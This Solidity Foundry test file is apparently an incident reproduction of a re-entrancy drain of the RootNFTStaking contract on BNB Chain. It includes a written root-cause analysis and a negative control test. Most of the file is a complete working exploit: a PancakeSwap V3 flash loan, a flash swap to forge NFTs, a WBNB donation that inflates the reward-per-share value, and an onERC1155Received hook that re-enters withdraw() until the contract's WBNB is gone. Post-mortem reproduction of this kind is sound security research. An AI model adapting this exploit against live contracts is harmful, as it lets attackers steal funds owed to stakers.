// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// RootNFTStaking withdraw() re-entrancy drain PoC (BNB Chain, 2026-12-14). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive.
// Every protocol call is a typed call on the real BSC contracts in the snapshot: the
// PancakeSwap V3 flash loan, the SHARFT/WBNB pair flash swap, the SHARFT forge/unforge, and
// RootNFTStaking's deposit/withdraw. The only cheats are deal()/vm.label in the negative
// control; the exploit path uses no deal.
//
// @KeyInfo - Total Lost : 7.355 WBNB (~3.3K USD), the whole WBNB balance of RootNFTStaking (rewards owed to NFT stakers)
// Attacker : https://bscscan.com/address/0xdcd0abd3daac6399f2eba94260f907072e338087
// Attack Contract : https://bscscan.com/address/0xf41e463d7b7263016aed70dc0f9054d3504c2acd
// Vulnerable Contract : https://bscscan.com/address/0x9b64414532837ce2a72c19e4f7dfdab8d234bec2
// Attack Tx : https://bscscan.com/tx/0x7c4aba9e3cb08aa6e82da79d990490bdd2be2213360dee5c40be558160e7f522
//
// @Analysis
// RootNFTStaking (verified) pays WBNB to stakers of ERC-1155 NFTs. Two things in it combine.
// (1) updatePool() counts every WBNB that arrives in the contract as new reward
//     (totalReward += rewardToken.balanceOf(this) - lastRewardBalance) and adds the pool's share of it to
//     accRewardPerShare, so anyone can raise accRewardPerShare by sending WBNB to the contract.
// (2) withdraw() pays pending = amountStaked * accRewardPerShare / 1e12 - rewardDebt, then lowers amountStaked and
//     calls nftToken.safeTransferFrom(this, msg.sender, ...), and only AFTER that call writes
//     user.rewardDebt = amountStaked * accRewardPerShare / 1e12. The ERC-1155 transfer calls the receiver's
//     onERC1155Received, so the receiver can call withdraw() again while rewardDebt is still the old value and is paid
//     the pending reward again (one NFT less each time).
// The attacker forges 40 NFTs out of SHARFT (flash-swapped from the SHARFT/WBNB pair), stakes them, sends 230 WBNB to
// the staking contract to inflate accRewardPerShare, and calls withdraw(pool, 1). The re-entered withdraws repeat the
// inflated payment with 39, 38, ... NFTs until the contract's WBNB is gone: the 230 WBNB sent in plus the 7.355 WBNB
// that was already there. The NFTs go back to SHARFT and the pair is repaid. The 230 WBNB is a PancakeSwap V3 flash
// loan (USDT/WBNB 0.01% pool). No market price is read: the value inflated is the contract's own reward-per-share.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IERC1155 {
    function balanceOf(address, uint256) external view returns (uint256);
    function setApprovalForAll(address, bool) external;
}

interface IShard is IERC20 {
    function artId() external view returns (uint256);
    function feeRate() external view returns (uint256);
}

interface IStaking {
    function poolInfoCount() external view returns (uint256);
    function poolInfo(uint256) external view returns (uint256 artId, uint256 allocationPoints, uint256, uint256);
    function userInfo(uint256, address) external view returns (uint256 amountStaked, uint256 rewardDebt);
    function totalAllocationPoints() external view returns (uint256);
    function deposit(uint256 poolId, uint256 amount) external;
    function withdraw(uint256 poolId, uint256 amount) external;
    function updatePool(uint256 poolId) external;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouter {
    function getAmountOut(uint256, uint256, uint256) external pure returns (uint256);
}

contract RootNFTStaking_exp is Test {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IStaking constant STAKING = IStaking(0x9B64414532837CE2A72c19e4F7DfDaB8d234BEC2);
    IERC1155 constant NFT = IERC1155(0x7Ac8bF2a85F3f6a108c99C783c2229Abd75cC9cf);
    IShard constant SHARFT = IShard(0x8AB5DBC7A52ba9695e9e84f858E3aa8964b11E5c);
    IPair constant PAIR = IPair(0x681026Cb67022C5f3ADca0f4fF68aAd36f1976e9); // token0 = SHARFT, token1 = WBNB
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // USDT/WBNB 0.01%, token1 = WBNB
    uint256 constant NFTS = 40; // staked in the attack (SHARFT holds 76 of art 170)
    uint256 constant SHARFT_BUY = 0.32 ether; // WBNB spent on SHARFT for forge fees and transfer taxes (attack: 0.3107)

    uint256 poolId;
    uint256 artId;
    uint256 donation;
    bool controlMode; // when true, onERC1155Received does NOT re-enter withdraw()

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 139373438);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(STAKING), "RootNFTStaking");
        vm.label(address(NFT), "ROOT NFT");
        vm.label(address(SHARFT), "SHARFT");
        vm.label(address(PAIR), "SHARFT/WBNB pair");
        vm.label(address(FLASH_POOL), "PancakeV3 USDT/WBNB pool");
        NFT.setApprovalForAll(address(STAKING), true);
        NFT.setApprovalForAll(address(SHARFT), true);
        artId = SHARFT.artId();
        while (true) {
            (uint256 id,,,) = STAKING.poolInfo(poolId);
            if (id == artId) break;
            poolId++;
        }
    }

    function testExploit() public {
        uint256 stakingWbnb = WBNB.balanceOf(address(STAKING));
        int256 net = run();
        assertEq(WBNB.balanceOf(address(STAKING)), 0);
        assertGt(net, int256(stakingWbnb * 9 / 10));
    }

    // Negative control: the SAME entry (forge 40 NFTs, stake them, donate the same WBNB, withdraw)
    // but with the re-entrancy DISABLED (controlMode makes onERC1155Received a no-op). One honest
    // withdraw only pays the attacker's own pro-rata share of the donated WBNB, so the benign round
    // trip loses money and the staking contract is NOT drained. This isolates the withdraw()
    // re-entrancy as the sole source of the attacker's gain. Cheat-OK: the working capital is dealt
    // instead of flash-borrowed because the benign path has nothing to repay with.
    function testControl_NoReentryNoProfit() public {
        controlMode = true;
        uint256 stakingWbnb = WBNB.balanceOf(address(STAKING));
        donation = donationFor(stakingWbnb);
        deal(address(WBNB), address(this), donation + SHARFT_BUY);
        uint256 before = WBNB.balanceOf(address(this));
        acquireStakeDonateWithdraw();
        int256 net = int256(WBNB.balanceOf(address(this))) - int256(before);
        emit log_named_decimal_int("control net WBNB (no reentry)", net, 18);
        emit log_named_decimal_uint("staking contract WBNB after (control)", WBNB.balanceOf(address(STAKING)), 18);
        assertLt(net, 0);
        assertGt(WBNB.balanceOf(address(STAKING)), 0);
    }

    function run() internal returns (int256 net) {
        uint256 stakingWbnb = WBNB.balanceOf(address(STAKING));
        donation = donationFor(stakingWbnb);
        uint256 wbnbStart = WBNB.balanceOf(address(this));
        FLASH_POOL.flash(address(this), 0, donation + SHARFT_BUY, "");

        net = int256(WBNB.balanceOf(address(this))) - int256(wbnbStart);
        emit log_named_decimal_uint("WBNB sent to the staking contract", donation, 18);
        emit log_named_decimal_uint("staking contract WBNB before", stakingWbnb, 18);
        emit log_named_decimal_uint("staking contract WBNB after", WBNB.balanceOf(address(STAKING)), 18);
        emit log_named_decimal_int("attacker net WBNB", net, 18);
        emit log_named_decimal_uint("attacker SHARFT left", SHARFT.balanceOf(address(this)), 18);
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL));
        acquireStakeDonateWithdraw();
        WBNB.transfer(address(FLASH_POOL), donation + SHARFT_BUY + fee1);
    }

    // Buy some SHARFT to cover the round-trip fees, flash-swap the rest the forge needs, and do the
    // stake/donate/withdraw inside pancakeCall. Shared by the flash path (testExploit) and the
    // flash-free benign path (testControl).
    function acquireStakeDonateWithdraw() internal {
        // 1. Buy some SHARFT to cover what the round trip through the NFTs costs.
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        WBNB.transfer(address(PAIR), SHARFT_BUY);
        PAIR.swap(ROUTER.getAmountOut(SHARFT_BUY, r1, r0), 0, address(this), "");

        // 2. Flash-swap the rest of the SHARFT that forging NFTS costs; the work happens in pancakeCall.
        uint256 short = NFTS * forgeCost() - SHARFT.balanceOf(address(this));
        PAIR.swap(grossUp(short), 0, address(this), "1");
    }

    function pancakeCall(address, uint256 borrowed, uint256, bytes calldata) external {
        require(msg.sender == address(PAIR));
        shard(0x2d3ca4e8); // SHARFT -> NFTs
        STAKING.deposit(poolId, NFTS);
        WBNB.transfer(address(STAKING), donation);
        STAKING.withdraw(poolId, 1);
        (uint256 staked,) = STAKING.userInfo(poolId, address(this));
        if (staked != 0) STAKING.withdraw(poolId, staked);
        shard(0xc9d7f61f); // NFTs -> SHARFT
        SHARFT.transfer(address(PAIR), grossUp(borrowed * 10000 / 9975 + 1));
    }

    // Called by the NFT in the middle of RootNFTStaking.withdraw(), before rewardDebt is written. The next withdraw
    // is paid amountStaked * accRewardPerShare / 1e12 - (stale) rewardDebt, so re-enter while that is positive.
    function onERC1155Received(address, address from, uint256, uint256, bytes calldata) external returns (bytes4) {
        if (!controlMode && msg.sender == address(NFT) && from == address(STAKING)) {
            (uint256 staked, uint256 debt) = STAKING.userInfo(poolId, address(this));
            (,,, uint256 acc) = STAKING.poolInfo(poolId);
            if (staked * acc / 1e12 > debt && WBNB.balanceOf(address(STAKING)) != 0) STAKING.withdraw(poolId, 1);
        }
        return this.onERC1155Received.selector;
    }

    // WBNB to send in so that the repeated claims add up to the WBNB sent in plus what the contract already holds.
    // Found from the pool's state by raising the amount in 10% steps until the claims cover it.
    function donationFor(uint256 stakingWbnb) internal returns (uint256 d) {
        STAKING.updatePool(poolId);
        (, uint256 alloc,, uint256 acc) = STAKING.poolInfo(poolId);
        uint256 total = STAKING.totalAllocationPoints();
        uint256 supply = NFT.balanceOf(address(STAKING), artId) + NFTS;
        uint256 debt = NFTS * acc / 1e12;
        for (d = stakingWbnb; d < 100 * stakingWbnb; d = d * 11 / 10) {
            uint256 accAfter = acc + d * alloc / total * 1e12 / supply;
            uint256 claims;
            for (uint256 k = NFTS; k != 0 && k * accAfter / 1e12 > debt; k--) {
                claims += k * accAfter / 1e12 - debt;
            }
            if (claims >= d + stakingWbnb) return d;
        }
        revert("too few NFTs");
    }

    function forgeCost() internal view returns (uint256) {
        (bool ok, bytes memory ret) = address(SHARFT).staticcall(abi.encodeWithSelector(0xf3dd0adc));
        require(ok);
        return abi.decode(ret, (uint256));
    }

    function shard(bytes4 selector) internal {
        (bool ok,) = address(SHARFT).call(abi.encodeWithSelector(selector, NFTS));
        require(ok, "SHARFT call failed");
    }

    // Amount to send so that `net` arrives after SHARFT's transfer tax.
    function grossUp(uint256 net) internal view returns (uint256) {
        return net * 10000 / (10000 - SHARFT.feeRate()) + 1;
    }
}
